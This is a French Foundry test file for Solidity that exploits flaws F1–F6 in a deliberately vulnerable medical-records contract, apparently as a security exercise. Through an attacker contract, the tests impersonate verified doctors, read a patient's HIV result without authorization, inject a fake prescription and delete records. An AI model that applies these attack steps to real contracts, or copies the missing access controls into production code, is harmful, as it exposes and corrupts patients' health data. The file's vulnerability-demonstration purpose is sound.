// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Test, console2, Vm, stdError} from "forge-std/Test.sol";
import {MedSecure} from "../src/MedSecure_vulnerable.sol";
import {MedSecure_Attaquant} from "../src/MedSecure_Attaquant.sol";

/// @title  Étape 2 — Exploitation de MedSecure_vulnerable.sol
/// @notice Chaque test PROUVE qu'une faille F1..F10 est exploitable par MedSecure_Attaquant.
contract MedSecureVulnerableTest is Test {
    MedSecure internal ms;
    MedSecure_Attaquant internal att;

    address internal admin = makeAddr("admin");
    address internal medecin = makeAddr("drBenAli");
    address internal patient = makeAddr("patientAmira");
    address internal mallory = makeAddr("mallory");

    string internal constant NOM_PATIENT = "Amira Trabelsi";
    string internal constant TITRE = "Serologie VIH";
    string internal constant CONTENU = "VIH POSITIF - CD4 350/mm3"; // < 32 octets : stocké dans un seul slot

    function setUp() public {
        vm.warp(1_765_000_000);
        vm.prank(admin);
        ms = new MedSecure();

        // Scénario légitime : l'admin enregistre un médecin, le patient crée son dossier,
        // autorise le médecin, et le médecin dépose un résultat d'analyse.
        vm.prank(admin);
        ms.enregistrerActeur(medecin, "Dr Ben Ali", MedSecure.Role.Medecin);
        vm.startPrank(patient);
        ms.creerDossier(NOM_PATIENT);
        ms.accorderAcces(medecin);
        vm.stopPrank();
        vm.prank(medecin);
        ms.ajouterDocument(patient, TITRE, CONTENU);

        // L'attaquant (Mallory) déploie son contrat d'attaque contre la version vulnérable.
        vm.prank(mallory);
        att = new MedSecure_Attaquant(address(ms), false);
    }

    // ------------------------------------------------------------------ outils
    function _chaineCourte(bytes32 slotValeur) internal pure returns (string memory) {
        uint256 longueur = uint256(uint8(slotValeur[31])) / 2;
        bytes memory b = new bytes(longueur);
        for (uint256 i = 0; i < longueur; i++) {
            b[i] = slotValeur[i];
        }
        return string(b);
    }

    // ===================================================================== F1
    function test_F1_AttaquantSeDeclareMedecinVerifie() public {
        vm.prank(mallory);
        att.attaqueF1_UsurperRole("Dr Faux Medecin", uint8(MedSecure.Role.Medecin));

        (string memory nom, MedSecure.Role role, bool verifie) = ms.acteurs(address(att));
        console2.log("[F1] Acteur enregistre par l'attaquant :", nom);
        console2.log("[F1] Role obtenu (2 = Medecin)       :", uint8(role));
        console2.log("[F1] estVerifie                      :", verifie);
        assertEq(uint8(role), uint8(MedSecure.Role.Medecin));
        assertTrue(verifie, "F1 : l'attaquant est un medecin VERIFIE sans aucun controle");
    }

    function test_F1_AttaquantEcraseUnVraiMedecin() public {
        vm.prank(mallory);
        att.attaqueF1_EcraserActeur(medecin, "Compte radie", uint8(MedSecure.Role.Aucun));

        (string memory nom, MedSecure.Role role,) = ms.acteurs(medecin);
        console2.log("[F1] Nouvelle fiche du vrai medecin :", nom, "| role :", uint8(role));
        assertEq(nom, "Compte radie");
        assertEq(uint8(role), uint8(MedSecure.Role.Aucun));
    }

   // ===================================================================== F2
    function test_F2_AttaquantLitLesDocumentsDuPatient() public {
        // L'attaquant n'est PAS autorisé par le patient (accesAutorise[att] == false)
        assertEq(vm.load(address(ms), att.calculerSlotAcces(patient, address(att))), bytes32(0));

        vm.prank(mallory);
        (uint256 nb, string memory titre, string memory contenu) = att.attaqueF2_LireDocuments(patient);
        console2.log("[F2] Documents lus sans autorisation :", nb);
        console2.log("[F2] Titre   :", titre);
        console2.log("[F2] Contenu :", contenu);
        assertEq(nb, 1);
        assertEq(contenu, CONTENU, "F2 : donnees medicales exposees");
    }

    function test_F2_GetterPublicDossiersFuitLeNom() public {
        vm.prank(mallory);
        (string memory nomPatient, address proprietaire) = att.attaqueF2_LireMetadonnees(patient);
        console2.log("[F2] Nom du patient divulgue :", nomPatient);
        console2.log("[F2] Proprietaire            :", proprietaire);
        assertEq(nomPatient, NOM_PATIENT);
        assertEq(proprietaire, patient);
    }

    // ===================================================================== F3
    function test_F3_AttaquantInjecteUneFausseOrdonnance() public {
        vm.prank(mallory);
        att.attaqueF3_InjecterFauxDocument(patient, "Ordonnance", "Morphine 200mg x30 - Dr Faux");

        MedSecure.Document[] memory docs = ms.lireDocuments(patient);
        console2.log("[F3] Nombre de documents apres injection :", docs.length);
        console2.log("[F3] Faux document :", docs[1].titre, "-", docs[1].contenu);
        console2.log("[F3] Auteur (contrat attaquant)          :", docs[1].auteur);
        assertEq(docs.length, 2);
        assertEq(docs[1].auteur, address(att));
    }
    // ===================================================================== F4
    function test_F4_AttaquantSupprimeUnDocument() public {
        vm.prank(mallory);
        att.attaqueF4_SupprimerDocument(patient, 0);

        MedSecure.Document[] memory docs = ms.lireDocuments(patient);
        console2.log("[F4] Longueur du tableau apres suppression :", docs.length);
        console2.log("[F4] Titre apres suppression (vide)        :", docs[0].titre);
        console2.log("[F4] Auteur apres suppression              :", docs[0].auteur);
        assertEq(docs.length, 1, "le trou reste dans le tableau");
        assertEq(bytes(docs[0].contenu).length, 0, "F4 : preuve medicale detruite");
        assertEq(docs[0].auteur, address(0));
    }

    // ===================================================================== F5
    function test_F5_AttaquantEffaceLeDossierComplet() public {
        bytes32 slotAcces = att.calculerSlotAcces(patient, medecin);
        assertEq(uint256(vm.load(address(ms), slotAcces)), 1);

        vm.prank(mallory);
        att.attaqueF5_SupprimerDossier(patient);

        (string memory nom, address proprietaire) = ms.dossiers(patient);
        console2.log("[F5] Nom apres suppression (vide)  :", nom);
        console2.log("[F5] Proprietaire apres suppression:", proprietaire);
        console2.log("[F5] Documents restants            :", ms.lireDocuments(patient).length);
        assertEq(bytes(nom).length, 0);
        assertEq(proprietaire, address(0));
        assertEq(ms.lireDocuments(patient).length, 0, "F5 : dossier medical integralement perdu");

        // Effet de bord : delete ne nettoie PAS le mapping accesAutorise (autorisation fantôme)
        uint256 accesFantome = uint256(vm.load(address(ms), slotAcces));
        console2.log("[F5] accesAutorise[medecin] apres delete (1 = toujours vrai) :", accesFantome);
        assertEq(accesFantome, 1, "F5 : autorisation orpheline conservee");
    }

    // ===================================================================== F6
    function test_F6_AttaquantDevalideUnMedecinEtValideUnComplice() public {
        address complice = makeAddr("complice");
        vm.startPrank(mallory);
        att.attaqueF6_ModifierVerification(medecin, false);
        att.attaqueF6_ModifierVerification(complice, true);
        vm.stopPrank();

        (,, bool verifMedecin) = ms.acteurs(medecin);
        (,, bool verifComplice) = ms.acteurs(complice);
        console2.log("[F6] Vrai medecin verifie ? :", verifMedecin);
        console2.log("[F6] Complice verifie ?     :", verifComplice);
        assertFalse(verifMedecin);
        assertTrue(verifComplice);
    }

}
